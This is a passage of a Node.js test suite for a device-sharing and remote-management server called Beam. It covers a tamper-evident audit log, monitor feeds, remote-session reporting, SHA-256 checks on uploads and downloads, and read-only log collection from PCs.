    assert.deepEqual([c.kind, c.act, c.by.id, c.by.name, c.pc.id, c.pc.name], ['command', 'run', 'rclaptop001', 'Robin Laptop', 'rcdesk00001', 'Desktop']);
    assert.equal(c.what, 'ran a PowerShell command as the signed-in user');
    assert.ok(!/hunter2|Get-Date/.test(c.what), 'what never has the text');
    assert.deepEqual(c.d, { shell: 'powershell', as: 'user', chars: `Get-Date\n${secret}`.length, text: `Get-Date\n${secret}` });
    assert.deepEqual(c.from, { ip: RC_NET.laptop.ip4, node: 'robin-laptop', user: RC_USER });
    assert.match(c.h, /^[a-f0-9]{64}$/);
    assert.equal(c.end.ref, c.seq);
    assert.match(c.end.what, /^the command ended \(exit code 1, [\d.]+ s\)$/);
    const sha = crypto.createHash('sha256').update(Buffer.from(printed, 'utf8')).digest('hex');
    assert.deepEqual(c.end.d, { code: 1, ms: 950, out: { bytes: Buffer.byteLength(printed), sha256: sha } });
    r = await s.req('GET', `/api/audit/${c.seq}/output`, { headers: laptop });
    assert.equal(r.status, 200);
    assert.match(r.headers['content-type'], /^text\/plain; charset=utf-8/);
    assert.equal(r.body, printed);
    assert.equal((await s.req('GET', `/api/audit/${c.end.seq}/output`, { headers: laptop })).status, 404, 'only a command’s own entry');
    assert.equal((await s.req('GET', '/api/audit/999/output', { headers: laptop })).status, 404);
    // The words find it (its text too); filters.
    assert.equal((await aud('?q=hunter2')).json.entries.length, 1);
    assert.equal((await aud('?q=nothing-like-it')).json.entries.length, 0);
    assert.equal((await aud('?pc=rcphone0001')).json.entries.length, 0);
    assert.ok((await aud('?pc=rcdesk00001')).json.entries.length >= 3);
    // Remote control: asked, and its end (by whom, why).
    r = await t.start(laptop);
    assert.equal(r.status, 201, r.body);
    assert.equal((await t.rc('POST', `sessions/${r.json.id}/end`, laptop, {})).status, 204);
    let ctl;
    await waitFor(async () => { ctl = (await aud('?kind=control')).json.entries; return ctl.length === 1 && ctl[0].end; }, 3000);
    assert.deepEqual([ctl[0].act, ctl[0].what, ctl[0].d.kind, ctl[0].end.by.id, ctl[0].end.d.reason, ctl[0].end.d.live], ['start', 'asked to control it', 'view', 'rclaptop001', 'stopped', false]);
    // Ringing (any device), and a sign-in that may not read it.
    assert.equal((await s.req('POST', '/api/devices/rcphone0001/ring', { headers: json(laptop), body: '{}' })).status, 202);
    assert.match((await aud('?kind=power')).json.entries[0].what, /^rang it/);
    assert.equal((await s.req('GET', '/api/audit')).status, 401);
    assert.equal((await s.req('GET', '/api/audit/verify')).status, 401);
    // The chain checks; a line changed on disk doesn't, and says where.
    r = await s.req('GET', '/api/audit/verify', { headers: laptop });
    assert.equal(r.status, 200);
    assert.equal(r.json.ok, true, r.body);
    assert.ok(r.json.checked >= 6 && r.json.outputs === 1, r.body);
    const dir = path.join(s.data, 'audit');
    const month = fs.readdirSync(dir).find(f => /^\d{4}-\d{2}\.jsonl$/.test(f));
    const file = path.join(dir, month);
    const before = fs.readFileSync(file, 'utf8');
    assert.ok(before.includes('hunter2-not-real'), 'the record keeps the text');
    assert.equal(fs.readFileSync(path.join(dir, 'output', `${c.seq}.txt`), 'utf8'), printed);
    fs.writeFileSync(file, before.replace('hunter2-not-real', 'hunter3-not-real'));
    r = await s.req('GET', '/api/audit/verify', { headers: laptop });
    assert.equal(r.json.ok, false);
    assert.match(r.json.broken.why, /changed after it was written/);
    assert.equal(r.json.broken.month, month.slice(0, 7));
    fs.writeFileSync(file, before);
    fs.appendFileSync(path.join(dir, 'output', `${c.seq}.txt`), 'x');
    assert.match((await s.req('GET', '/api/audit/verify', { headers: laptop })).json.broken.why, new RegExp(`output of entry ${c.seq} was changed`));
    fs.writeFileSync(path.join(dir, 'output', `${c.seq}.txt`), printed);
    assert.equal((await s.req('GET', '/api/audit/verify', { headers: laptop })).json.ok, true);
    // In an export (the master key), the months and the outputs.
    r = await s.req('GET', '/api/admin/export', { headers: { Authorization: `Bearer ${t.K}` }, raw: true });
    assert.equal(r.status, 200);
    const tarText = zlib.gunzipSync(r.body).toString('latin1');
    assert.ok(tarText.includes(`audit/${month}`) && tarText.includes(`audit/output/${c.seq}.txt`), 'the audit record is in the export');
    // The hub's feed: only work PCs' entries, who/what/when, never the details.
    r = await post(s, '/api/work/feeds', { name: 'Site Hub' }, laptop);
    assert.equal(r.status, 201, r.body);
    const feedKey = r.json.key;
    const feed = async () => (await s.req('GET', '/api/monitor', { headers: { Authorization: `Bearer ${feedKey}` } })).json;
    let f = await feed();
    assert.deepEqual(f.audit, [], 'Desktop isn’t a work PC');
    assert.equal(f.auditSeq, (await aud()).json.seq);
    // (1.59.2) It says what the list covers and how many it left out on purpose (here: every entry, all of today's).
    const workIds = feedOf => feedOf.devices.filter(x => x.work).map(x => x.id).sort();
    assert.deepEqual(f.auditScope.pcs, workIds(f), 'the ids its list covers: the work PCs');
    assert.ok(!f.auditScope.pcs.includes('rcdesk00001'));
    assert.ok(Math.abs(f.auditScope.since - (Date.now() - 86400e3)) < 60e3 && !f.auditScope.cut && !f.auditScope.error, JSON.stringify(f.auditScope));
    assert.equal(f.auditLeftOut, f.auditSeq, 'every entry left out, and counted');
    assert.equal((await s.req('PUT', '/api/devices/rcdesk00001/work', { headers: json(laptop), body: JSON.stringify({ work: true }) })).status, 200);
    f = await feed();
    const cmdFeed = f.audit.find(e => e.kind === 'command');
    assert.ok(cmdFeed, JSON.stringify(f.audit).slice(0, 300));
    assert.deepEqual(Object.keys(cmdFeed).sort(), ['act', 'at', 'by', 'end', 'from', 'kind', 'pc', 'seq', 'what']);
    assert.deepEqual(cmdFeed.from, { node: 'robin-laptop', user: RC_USER });
    assert.deepEqual(cmdFeed.pc, { id: 'rcdesk00001', name: 'Desktop' });
    assert.match(cmdFeed.end.what, /exit code 1/);
    assert.ok(f.audit.some(e => e.kind === 'access' && e.act === 'work'), 'made a work PC');
    assert.ok(!f.audit.some(e => e.pc.id !== 'rcdesk00001'), 'only work PCs');
    assert.equal(f.auditLeftOut + f.audit.reduce((n, e) => n + (e.end ? 2 : 1), 0), f.auditSeq, 'what’s listed and what’s left out: every entry');
    assert.ok(f.auditLeftOut > 0 && f.auditLeftOut < f.auditSeq, String(f.auditLeftOut));
    assert.ok(f.auditScope.pcs.includes('rcdesk00001') && f.auditScope.pcs.length === workIds(f).length, JSON.stringify(f.auditScope.pcs));
    const feedText = JSON.stringify(f.audit);
    assert.ok(!/hunter2|Get-Date|Thursday|not recognized|"d":|"ip":/.test(feedText), 'never a command’s text, output or details');
    // The activity log stays as it was: never the command or its output.
    assert.ok(!/hunter2|Get-Date|Thursday|not recognized/.test(s.out));
    // A restart picks the chain up where it was.
    const last = (await aud()).json.seq;
    pcEv.close();
    await s.stop();
    t.s = await startServer('audit', 8791, { env: t.env, keep: true });
    assert.equal((await t.s.req('POST', '/api/devices/rcphone0001/ring', { headers: json(laptop), body: JSON.stringify({ stop: true }) })).status, 202);
    const after = (await t.s.req('GET', '/api/audit', { headers: laptop })).json.entries[0];
    assert.deepEqual([after.seq, after.kind, after.act, after.what], [last + 1, 'power', 'ring-stop', 'stopped it ringing']);
    assert.equal((await t.s.req('GET', '/api/audit/verify', { headers: laptop })).json.ok, true);
  } finally { await t.stop(); }
});

test('1.60 the hub’s feed with your own PCs too: a PC added to its audit list (a trusted sign-in made to last; computers only; never a work PC, always there), its entries as a work PC’s; switched off or removed, what was done before still reaches the hub', async () => {
  const t = await rcSetup('auditfeed', { env: { BEAM_TAILSCALE_OWNERS: RC_USER } });
  try {
    const { s, laptop, phone } = t;
    const set = (id, body, h = laptop) => s.req('PUT', `/api/devices/${id}/audit-feed`, { headers: json(h), body: JSON.stringify(body) });
    const ring = (id, h = laptop) => s.req('POST', `/api/devices/${id}/ring`, { headers: json(h), body: '{}' });
    const dev = async id => (await s.req('GET', '/api/devices', { headers: laptop })).json.devices.find(d => d.id === id);
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('audit-feed'));
    const key = (await post(s, '/api/work/feeds', { name: 'Site Hub' }, laptop)).json.key;
    const feed = async () => {
      const f = (await s.req('GET', '/api/monitor', { headers: { Authorization: `Bearer ${key}` } })).json;
      assert.equal(f.auditLeftOut + f.audit.reduce((n, e) => n + (e.end ? 2 : 1), 0), f.auditSeq, 'listed and left out: every entry');
      return f;
    };
    // Not from the feed's own key, no sign-in, one that isn't trusted, or a wrong body; only a computer.
    const auto = await post(s, '/api/autopair', { client: 'app', name: 'Tablet', platform: 'android' }, viaServe(RC_NET.phone.ip4, RC_USER));
    assert.equal(auto.status, 200, auto.body);
    const tablet = { Authorization: `Bearer ${auto.json.key}`, 'X-Beam-Device-Id': auto.json.you, 'X-Beam-Platform': 'android', ...from(RC_NET.phone.ip4) };
    const refused = await set('rcdesk00001', { on: true }, tablet);
    assert.deepEqual([refused.status, refused.json.reason], [403, 'trusted'], refused.body);
    assert.equal((await set('rcdesk00001', { on: true }, { Authorization: `Bearer ${key}` })).status, 401);
    assert.equal((await set('rcdesk00001', { on: true }, {})).status, 401);
    assert.equal((await set('rcdesk00001', { on: 'yes' })).status, 400);
    assert.equal((await set('rcphone0001', { on: true })).status, 400);
    assert.equal((await set('nosuchdevice1', { on: true })).status, 404);
    await ring('rcdesk00001');
    await ring('rcother0001');
    let f = await feed();
    assert.deepEqual([f.audit, f.auditScope.pcs], [[], []]);
    // On: its entries, and only its.
    let r = await set('rcdesk00001', { on: true });
    assert.deepEqual([r.status, r.json], [200, { device: 'rcdesk00001', on: true }], r.body);
    assert.equal((await set('rcdesk00001', { on: true })).status, 200, 'again: nothing new');
    assert.deepEqual([(await dev('rcdesk00001')).auditFeed, (await dev('rcother0001')).auditFeed, (await dev('rcdesk00001')).work], [true, undefined, undefined]);
    f = await feed();
    assert.deepEqual(f.auditScope.pcs, ['rcdesk00001']);
    assert.deepEqual(f.audit.map(e => [e.kind, e.act, e.pc.id, e.by.id]), [['access', 'audit-feed', 'rcdesk00001', 'rclaptop001'], ['power', 'ring', 'rcdesk00001', 'rclaptop001']]);
    assert.ok(!/"d":|feedEnds|"ip":/.test(JSON.stringify(f.audit)), 'never the details');
    // Off: the hub still hears what was done until then and that it was switched off, nothing after it.
    await ring('rcdesk00001', phone);
    assert.equal((await set('rcdesk00001', { on: false })).json.on, false);
    await ring('rcdesk00001');
    f = await feed();
    assert.deepEqual(f.auditScope.pcs, []);
    assert.deepEqual(f.audit.map(e => [e.act, e.by.id]), [['audit-feed-off', 'rclaptop001'], ['ring', 'rcphone0001'], ['audit-feed', 'rclaptop001'], ['ring', 'rclaptop001']]);
    assert.equal((await dev('rcdesk00001')).auditFeed, undefined);
    // A work PC is always there (no switch); one of yours again, its last entry is there too.
    const work = on => s.req('PUT', '/api/devices/rcother0001/work', { headers: json(laptop), body: JSON.stringify({ work: on }) });
    assert.equal((await work(true)).status, 200);
    r = await set('rcother0001', { on: false });
    assert.deepEqual([r.status, r.json.reason], [409, 'work']);
    assert.deepEqual((await feed()).auditScope.pcs, ['rcother0001']);
    assert.equal((await work(false)).status, 200);
    f = await feed();
    assert.deepEqual([f.auditScope.pcs, f.audit.filter(e => e.pc.id === 'rcother0001').map(e => e.act)], [[], ['work-off', 'work', 'ring']]);
    // Kept on the disk; removed from Beam, its last entries still reach the hub.
    assert.equal((await set('rcdesk00001', { on: true })).status, 200);
    await waitFor(() => /"auditFeed"/.test(fs.readFileSync(path.join(s.data, 'devices.json'), 'utf8')));
    await ring('rcdesk00001', phone);
    assert.equal((await s.req('DELETE', '/api/devices/rcdesk00001', { headers: laptop })).status, 204);
    f = await feed();
    assert.ok(!f.auditScope.pcs.includes('rcdesk00001'));
    assert.deepEqual(f.audit.filter(e => e.pc.id === 'rcdesk00001').slice(0, 2).map(e => [e.act, e.by.id]), [['remove', 'rclaptop001'], ['ring', 'rcphone0001']]);
    assert.match(s.out, /The monitor feeds get Desktop's audit entries \(Robin Laptop\)/);
  } finally { await t.stop(); }
});

test('1.56.1 the hosts file without Tailscale’s own entries (the work agent 1.8.1, Windows 1.44.1): how many were left out kept, a bad count dropped', async () => {
  const s = await startServer('hosts1561', 8793);
  try {
    const pc = app(s.key, 'officepc1561', 'Server Room Desktop', 'windows', { 'X-Beam-App-Version': '1.44.1', ...from('100.64.56.12') });
    const old = app(s.key, 'oldpc001561', 'Old Desktop', 'windows', { 'X-Beam-App-Version': '1.44.0', ...from('100.64.56.13') });
    const own = app(s.key, 'ownpc001561', 'Owner Laptop', 'windows', from('100.64.56.14'));
    for (const h of [pc, old, own]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const put = (h, hosts) => s.req('PUT', '/api/devices/me/status', { headers: json(h),
      body: JSON.stringify({ health: { at: Date.now(), checks: [], security: { firewall: { domain: true }, smb1: { server: false }, hosts } } }) });
    assert.equal((await put(pc, { sha256: 'a'.repeat(64), lines: 2, tailscale: 15 })).status, 204);
    assert.equal((await put(old, { sha256: 'b'.repeat(64), lines: 19, tailscale: -3 })).status, 204);
    const list = (await s.req('GET', '/api/devices', { headers: own })).json.devices;
    const hostsOf = h => list.find(x => x.id === h['X-Beam-Device-Id']).status.health.security.hosts;
    assert.deepEqual(hostsOf(pc), { sha256: 'a'.repeat(64), lines: 2, tailscale: 15 });
    assert.deepEqual(hostsOf(old), { sha256: 'b'.repeat(64), lines: 19 });
    const key = (await post(s, '/api/work/feeds', { name: 'Site Hub' }, own)).json.key;
    const f = (await s.req('GET', '/api/monitor', { headers: { Authorization: `Bearer ${key}` } })).json.devices.find(x => x.id === pc['X-Beam-Device-Id']);
    assert.equal(f.status.health.security.hosts.tailscale, 15, 'in the monitor feed too');
  } finally { await s.stop(); }
});

test('1.56 who remotes in (the work agent 1.8, Windows 1.44): a Remote Desktop session’s client computer in `screens`, sessions in through remote tools in health; checked and cut; in Device info’s status and the monitor feed', async () => {
  const s = await startServer('remote156', 8793);
  try {
    const K = s.key;
    const pc = app(K, 'officepc0156', 'Server Room Desktop', 'windows', { 'X-Beam-App-Version': '1.44.0', ...from('100.64.56.2') });
    const own = app(K, 'ownpc000156', 'Owner Laptop', 'windows', from('100.64.56.4'));
    for (const h of [pc, own]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const t = Date.now(), iso = ms => new Date(ms).toISOString().replace(/\.\d{3}Z$/, 'Z');
    const body = {
      screens: [{ id: 1, user: 'robin', state: 'active', console: true, clientName: 'NOT-RDP' },
        { id: 3, user: 'OFFICE\\vendor', state: 'active', rdp: true, clientName: 'VENDOR-LT', clientAddress: '203.0.113.7' },
        { id: 4, user: 'x', state: 'disconnected', rdp: true, clientAddress: 'not an address' }],
      health: { at: t, checks: [], remoteSessions: { since: iso(t - 864e5), until: iso(t),
        sessions: [{ tool: 'TeamViewer', at: iso(t - 7200e3), end: iso(t - 7000e3), from: '123456789', who: 'Eric Test', user: 'robin', via: 'RemoteControl', direction: 'in', extra: 1 },
          { tool: 'AnyDesk', at: 'yesterday' }, { at: iso(t) }],
        connected: [{ tool: 'cRSP', adapter: 'Local Area Connection', ipv4: ['14.252.178.207', 'bad'] }] } },
    };
    assert.equal((await s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify(body) })).status, 204);
    const d = (await s.req('GET', '/api/devices', { headers: own })).json.devices.find(x => x.id === pc['X-Beam-Device-Id']);
    assert.deepEqual(d.status.screens, [{ id: 1, user: 'robin', state: 'active', console: true },
      { id: 3, user: 'OFFICE\\vendor', state: 'active', rdp: true, clientName: 'VENDOR-LT', clientAddress: '203.0.113.7' },
      { id: 4, user: 'x', state: 'disconnected', rdp: true }]);
    const r = d.status.health.remoteSessions;
    assert.deepEqual(r.sessions, [{ tool: 'TeamViewer', at: iso(t - 7200e3), end: iso(t - 7000e3), from: '123456789', who: 'Eric Test', user: 'robin', via: 'RemoteControl', direction: 'in' }]);
    assert.deepEqual(r.connected, [{ tool: 'cRSP', adapter: 'Local Area Connection', ipv4: ['14.252.178.207'] }]);
    const key = (await post(s, '/api/work/feeds', { name: 'Site Hub' }, own)).json.key;
    const f = (await s.req('GET', '/api/monitor', { headers: { Authorization: `Bearer ${key}` } })).json.devices.find(x => x.id === pc['X-Beam-Device-Id']);
    assert.deepEqual([f.status.screens[1].clientAddress, f.status.health.remoteSessions.sessions[0].who], ['203.0.113.7', 'Eric Test']);
  } finally { await s.stop(); }
});

test('1.55.1 a build in dist that can’t be read (an antivirus holding it) is left out of the update offers; the others are still offered', async () => {
  const s = await startServer('dist1551', 8793);
  try {
    const own = app(s.key, 'ownpc001551', 'Owner Laptop', 'windows', from('100.64.55.8'));
    assert.equal((await s.req('GET', '/api/me', { headers: own })).status, 200);
    // the Windows app readable; the work agent's file unreadable (a folder in its place reads as EISDIR, as a held file fails)
    fs.writeFileSync(path.join(s.dist, 'Beam.exe'), 'MZ windows app');
    fs.writeFileSync(path.join(s.dist, 'Beam.exe.json'), JSON.stringify({ version: '9.9.9', sha256: '0'.repeat(64), size: 14, sig: 'x' }));
    fs.mkdirSync(path.join(s.dist, 'BeamWork.exe'));
    fs.writeFileSync(path.join(s.dist, 'BeamWork.exe.json'), JSON.stringify({ version: '9.9.9', sha256: '0'.repeat(64), size: 1, sig: 'x' }));
    const r = await s.req('GET', '/api/updates', { headers: own });
    assert.equal(r.status, 200, `the answer still comes (was a 500): ${r.body}`);
    assert.equal(r.json.work, undefined, 'the unreadable one left out');
    await waitFor(() => /Couldn't read dist\\BeamWork\.exe for the update offers/.test(s.out), 5000);
  } finally { await s.stop(); }
});

test('1.40 a SHA-256 for every upload (the 2026-11-21 audit’s F1): kept while it arrives (a chunk that breaks off, a restart), the sender’s checked before it becomes an item (422 checksum, upload-cancelled damaged), the one-shot upload too, a forward keeps it, Repr-Digest on GET /api/file (a 206 too), lists and events leave it out; the partial file cut under the server is caught', async () => {
  let s = await startServer('sha140', 8797);
  try {
    const K = s.key;
    const h = app(K, 'shadev00140', 'Sha Desk', 'windows');
    const phone = app(K, 'shaphone140', 'Sha Phone', 'android');
    const oct = { ...h, 'Content-Type': 'application/octet-stream' };
    const sha = b => crypto.createHash('sha256').update(b).digest('hex');
    const digestOf = b => `sha-256=:${crypto.createHash('sha256').update(b).digest('base64')}:`;
    const look = async id => (await s.req('GET', `/api/uploads/${id}`, { headers: h })).json;
    let ev = await openEvents(s.port, phone);

    // The sender's at the start (any case); the item has it; the list and the item event don't; GET /api/file says it.
    const a = crypto.randomBytes(700_000);
    let init = await post(s, '/api/uploads', { name: 'a.bin', size: a.length, sha256: sha(a).toUpperCase() }, h);
    assert.equal(init.status, 201, init.body);
    const idA = init.json.id;
    let r = await s.req('PUT', `/api/uploads/${idA}?offset=0`, { headers: oct, body: a });
    assert.equal(r.status, 201, r.body);
    assert.equal(r.json.item.sha256, sha(a), 'the finishing answer has it');
    assert.equal((await s.req('GET', `/api/items/${idA}`, { headers: h })).json.sha256, sha(a));
    assert.ok(!('sha256' in (await s.req('GET', '/api/items', { headers: h })).json.items.find(i => i.id === idA)), 'lists leave it out');
    assert.ok(!('sha256' in (await ev.wait('item', d => d.id === idA)).data), 'the item event leaves it out');
    r = await s.req('GET', `/api/file/${idA}`, { headers: h, raw: true });
    assert.equal(r.headers['repr-digest'], digestOf(a));
    assert.equal(Buffer.compare(r.body, a), 0);
    r = await s.req('GET', `/api/file/${idA}`, { headers: { ...h, Range: 'bytes=100-' }, raw: true });
    assert.equal(r.status, 206);
    assert.equal(r.headers['repr-digest'], digestOf(a), 'the whole file’s, on a 206 too');
    const fwd = await post(s, `/api/items/${idA}/forward`, { to: [] }, h);
    assert.equal(fwd.status, 201, fwd.body);
    assert.equal((await s.req('GET', `/api/items/${fwd.json.id}`, { headers: h })).json.sha256, sha(a), 'a forward has the same bytes');
    assert.equal((await post(s, '/api/uploads', { name: 'x.bin', size: 3, sha256: 'abc' }, h)).status, 400, 'not a SHA-256');

    // A chunk that breaks off mid-way, then the rest with the sender's on the last PUT.
    const b = crypto.randomBytes(1_200_000);
    const idB = (await post(s, '/api/uploads', { name: 'b.bin', size: b.length }, h)).json.id;
    const stall = stalledPut(s.port, `/api/uploads/${idB}?offset=0`, h, b.length, b.subarray(0, 600_000));
    await waitFor(async () => (await look(idB)).received >= 600_000, 5000);
    stall.r.destroy();
    await stall.done;
    const kept = await waitFor(async () => { const u = await look(idB); return !u.busy && u.offset > 0 && u.offset; }, 5000);
    r = await s.req('PUT', `/api/uploads/${idB}?offset=${kept}&sha256=${sha(b)}`, { headers: oct, body: b.subarray(kept) });
    assert.equal(r.status, 201, r.body);
    assert.equal(r.json.item.sha256, sha(b));

    // The one-shot upload: its own, and the sender's checked.
    r = await s.req('PUT', `/api/file?name=one.txt&sha256=${sha('0123456789')}`, { headers: h, body: '0123456789' });
    assert.equal(r.status, 201, r.body);
    assert.equal(r.json.sha256, sha('0123456789'));
    r = await s.req('PUT', `/api/file?name=two.txt&sha256=${sha('something else')}`, { headers: h, body: '0123456789' });
    assert.equal(r.status, 422, r.body);
    assert.equal(r.json.code, 'checksum');
    assert.equal((await s.req('GET', '/api/items', { headers: h })).json.items.filter(i => i.name === 'two.txt').length, 0, 'never an item');

    // A restart in the middle (no hash survives it): rebuilt from the partial file; the sender's from the start kept.
    const c = crypto.randomBytes(900_000);
    const idC = (await post(s, '/api/uploads', { name: 'c.bin', size: c.length, sha256: sha(c) }, h)).json.id;
    assert.equal((await s.req('PUT', `/api/uploads/${idC}?offset=0`, { headers: oct, body: c.subarray(0, 400_000) })).json.offset, 400_000);
    ev.close();
    await s.req('POST', '/api/admin/shutdown', { headers: { Authorization: `Bearer ${K}` } });
    await s.exited;
    s = await startServer('sha140', 8797, { keep: true });
    r = await s.req('PUT', `/api/uploads/${idC}?offset=400000`, { headers: oct, body: c.subarray(400_000) });
    assert.equal(r.status, 201, r.body);
    assert.equal(r.json.item.sha256, sha(c));

    // The audit's finding 2: the partial file cut back under the running server (a second one on the same data used
    // to); the next bytes land after the cut and the size comes out right. The sender's SHA-256 says it isn't what
    // was sent: dropped, never an item, the devices told (damaged), the log says so.
    ev = await openEvents(s.port, phone);
    const d = crypto.randomBytes(1_000_000);
    const idD = (await post(s, '/api/uploads', { name: 'd.bin', size: d.length }, h)).json.id;
    assert.equal((await s.req('PUT', `/api/uploads/${idD}?offset=0`, { headers: oct, body: d.subarray(0, 500_000) })).json.offset, 500_000);
    fs.truncateSync(path.join(s.data, 'uploads', `${idD}.part`), 300_000);
    r = await s.req('PUT', `/api/uploads/${idD}?offset=500000`, { headers: oct, body: d.subarray(500_000, 700_000) });
    assert.equal(r.json.offset, 500_000, 'the server goes by its file: 300 KB, then 200 KB more');
    r = await s.req('PUT', `/api/uploads/${idD}?offset=500000&sha256=${sha(d)}`, { headers: oct, body: d.subarray(500_000) });
    assert.equal(r.status, 422, r.body);
    assert.equal(r.json.code, 'checksum');
    assert.match(r.json.error, /arrived damaged/);
    assert.equal((await s.req('GET', `/api/uploads/${idD}`, { headers: h })).status, 404, 'dropped');
    assert.equal((await s.req('GET', `/api/items/${idD}`, { headers: h })).status, 404, 'never an item');
    assert.ok(!fs.existsSync(path.join(s.data, 'uploads', `${idD}.part`)), 'its partial file gone');
    assert.ok(await ev.wait('upload-cancelled', x => x.id === idD && x.damaged === true));
    assert.match(s.out, /Upload of "d\.bin" \[\w+\] from Sha Desk arrived damaged: its SHA-256 isn't the one the sender gave, so it wasn't kept/);
    // Without one from the sender it becomes an item, with the SHA-256 of what the server has (a receiver's check
    // against Repr-Digest then passes or fails by what it got from here).
    const e = crypto.randomBytes(300_000);
    const idE = (await post(s, '/api/uploads', { name: 'e.bin', size: e.length }, h)).json.id;
    r = await s.req('PUT', `/api/uploads/${idE}?offset=0`, { headers: oct, body: e });
    assert.equal(r.json.item.sha256, sha(e));
    ev.close();
  } finally { await s.stop(); }
});

// (1.40) A proxy in front of a test server that flips the first byte of the next PUT to /api/uploads (`st.put`) or of
// the next GET /api/file answer (`st.get`): damage on the way, as nothing else in a test can make it.
function damagingProxy(target) {
  const st = { put: false, get: false };
  const flip = c => { const b = Buffer.from(c); b[0] ^= 0xff; return b; };
  const server = http.createServer((req, res) => {
    let up = req.method === 'PUT' && req.url.startsWith('/api/uploads/') && st.put && !(st.put = false);
    let down = req.method === 'GET' && req.url.startsWith('/api/file/') && st.get && !(st.get = false);
    const fwd = http.request({ host: '127.0.0.1', port: target, method: req.method, path: req.url, headers: req.headers, agent: false }, r2 => {
      res.writeHead(r2.statusCode, r2.headers);
      r2.on('data', c => { res.write(down && c.length ? flip(c) : c); if (c.length) down = false; });
      r2.on('end', () => res.end());
    });
    fwd.on('error', () => res.destroy());
    req.on('data', c => { fwd.write(up && c.length ? flip(c) : c); if (c.length) up = false; });
    req.on('end', () => fwd.end());
  });
  return new Promise(resolve => server.listen(0, '127.0.0.1', () => resolve({ port: server.address().port, st, close: () => { server.closeAllConnections(); server.close(); } })));
}

test('1.40 CLI (Beam for Linux 1.7): its SHA-256 with an upload (damaged on the way: refused, sent once more), a saved file checked against Repr-Digest (damaged: not saved)', async () => {
  const s = await startServer('sha140cli', 8798);
  const proxy = await damagingProxy(s.port);
  try {
    const home = homeDir('sha140cli');
    const env = { BEAM_URL: `http://127.0.0.1:${proxy.port}`, BEAM_KEY: s.key };
    const h = app(s.key, 'shacli00140', 'Check', 'windows');
    const sha = b => crypto.createHash('sha256').update(b).digest('hex');
    const data = crypto.randomBytes(3 * 1024 * 1024);
    const file = path.join(TMP, 'sha140-z.bin');
    fs.writeFileSync(file, data);
    proxy.st.put = true;
    let r = await cli(['send', file], { home, env });
    assert.equal(r.code, 0, r.out);
    assert.match(r.out, /sha140-z\.bin: arrived damaged at the server, sending it again/);
    assert.match(s.out, /Upload of "sha140-z\.bin" \[\w+\] from .+ arrived damaged/);
    const items = (await s.req('GET', '/api/items', { headers: h })).json.items.filter(i => i.name === 'sha140-z.bin');
    assert.equal(items.length, 1, 'one item, the good one');
    assert.equal((await s.req('GET', `/api/items/${items[0].id}`, { headers: h })).json.sha256, sha(data));
    const into = path.join(TMP, 'sha140-pull');
    proxy.st.get = true;
    r = await cli(['pull', items[0].id.slice(0, 8), into], { home, env });
    assert.notEqual(r.code, 0, r.out);
    assert.match(r.out, /sha140-z\.bin arrived damaged \(its SHA-256 isn't the server's\), so it wasn't saved/);
    assert.deepEqual(fs.existsSync(into) ? fs.readdirSync(into) : [], [], 'nothing saved, no part file left');
    r = await cli(['pull', items[0].id.slice(0, 8), into], { home, env });
    assert.equal(r.code, 0, r.out);
    assert.equal(sha(fs.readFileSync(path.join(into, 'sha140-z.bin'))), sha(data), 'saved whole the second time');
    fs.rmSync(file, { force: true });
  } finally {
    proxy.close();
    await s.stop();
  }
});

test('1.41 collecting from a PC (read only): only once allowed there (status collect, can.collect), from an approved lasting sign-in (the CLI too), its request and answer, the PC’s refusals and silence, checked fields; the log says who collected what kind, never what came back', async () => {
  const s = await startServer('collect141', 8799);
  try {
    const K = s.key;
    const admin = app(K, 'coladmin141', 'Robin Phone', 'android', from('100.64.41.1'));
    const pcH = app(K, 'colpc000141', 'Shop PC', 'windows', { 'X-Beam-App-Version': '1.32.0', ...from('100.64.41.2') });
    const oldH = app(K, 'colold00141', 'Old PC', 'windows', { 'X-Beam-App-Version': '1.31.0', ...from('100.64.41.3') });
    for (const h of [admin, pcH, oldH]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const cliKey = (await s.req('GET', '/api/pair', { headers: admin })).json.key;
    const cli = { Authorization: `Bearer ${cliKey}`, 'X-Beam-Device-Id': 'colcli00141', 'X-Beam-Device': 'beam-cli', 'X-Beam-Platform': 'cli', ...from('100.64.41.4') };
    assert.equal((await s.req('GET', '/api/me', { headers: cli })).status, 200);
    const ask = (h, pc, body) => s.req('POST', `/api/devices/${pc}/collect`, { headers: json(h), body: JSON.stringify(body) });
    const status = (h, body) => s.req('PUT', '/api/devices/me/status', { headers: json(h), body: JSON.stringify(body) }).then(r => r.status);
    const logged = re => waitFor(() => re.test(s.out), 5000).then(() => true, () => false);

    // Off until turned on at the PC; then can.collect; an app too old; offline (no stream); not a PC.
    let r = await ask(cli, 'colpc000141', { what: 'system' });
    assert.deepEqual([r.status, r.json.reason], [409, 'off'], r.body);
    assert.match(r.json.error, /Collecting is off on Shop PC/);
    assert.equal(await status(pcH, { collect: true }), 204);
    assert.equal(await status(oldH, { collect: true }), 204);
    assert.ok(await logged(/Shop PC lets approved devices collect its logs now/));
    const can = async id => (await s.req('GET', '/api/devices', { headers: admin })).json.devices.find(d => d.id === id)?.can?.collect;
    assert.equal(await can('colpc000141'), true);
    assert.equal(await can('colold00141'), false, 'its app is too old');
    assert.deepEqual([(r = await ask(cli, 'colold00141', { what: 'system' })).status, r.json.reason], [409, 'old-app']);
    assert.deepEqual([(r = await ask(cli, 'colpc000141', { what: 'system' })).status, r.json.reason], [409, 'offline']);
    assert.deepEqual([(r = await ask(cli, 'coladmin141', { what: 'system' })).status, r.json.reason], [409, 'not-windows']);

    // The PC online: a request arrives as collect-request with its fields (defaults filled in) and who asked; the
    // answer goes to the asker, with what, pc and at.
    const pc = await openEvents(s.port, pcH);
    await waitFor(async () => (await s.req('GET', '/api/devices', { headers: admin })).json.devices.find(d => d.id === 'colpc000141')?.online, 5000);
    const answerNext = async (fn, n = 1) => {
      const e = await pc.wait('collect-request', d => !answered.has(d.id), 8000);
      answered.add(e.data.id);
      const out = await fn(e.data);
      if (out) assert.equal((await s.req('POST', '/api/devices/me/collect', { headers: json(pcH), body: JSON.stringify({ id: e.data.id, ...out }) })).status, 204);
      return e.data;
    };
    const answered = new Set();
    const SECRET = 'disk 4 is failing: zebra-quartz';
    let asked = ask(cli, 'colpc000141', { what: 'events' });
